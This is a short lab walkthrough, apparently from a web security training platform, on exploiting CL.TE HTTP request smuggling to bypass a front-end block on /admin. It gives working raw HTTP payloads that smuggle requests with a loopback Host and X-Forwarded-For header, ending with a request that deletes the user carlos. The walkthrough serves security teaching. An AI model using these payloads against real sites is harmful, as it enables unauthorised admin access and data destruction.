# Exploiting HTTP request smuggling to bypass front-end security controls, CL.TE vulnerability

## 1. Lab Overview

The front-end blocks direct access to `/admin`, while the back-end does not support the same framing rules as the front-end. The objective is to smuggle a request to the internal admin panel and delete the user `carlos`.

## 2. Objective

Exploit the CL.TE parser difference and use the internal host headers expected by the back-end to bypass the front-end control.

## 3. Walkthrough

### Establish the smuggling behavior

Send a CL.TE probe that causes a subsequent request for `/404/` to be processed by the back-end.

![Initial CL.TE bypass request](img/1.png)

Use the following framing pattern:

```http
POST / HTTP/1.1
Host: YOUR-LAB-ID.web-security-academy.net
Content-Length: 66
Transfer-Encoding: chunked

e
q=smuggling&x=
0

GET /404/ HTTP/1.1
Content-Length: 3

a
```

Remove the leading space before `e` when entering the payload.

![CL.TE differential result](img/2.png)

### Access the admin panel

Add `Host: localhost` and the loopback forwarding header to the smuggled request for `/admin`:

```http
GET /admin/ HTTP/1.1
X-Forwarded-For: 127.0.0.1
Host: localhost
Content-Length: 3

a
```

![Smuggled request to the admin panel](img/3.png)

### Delete the user

Replace the smuggled path with the lab-specific deletion endpoint:

```http
GET /admin/delete?username=carlos HTTP/1.1
X-Forwarded-For: 127.0.0.1
Host: localhost
Content-Length: 3

a
```

![Smuggled delete request](img/4.png)
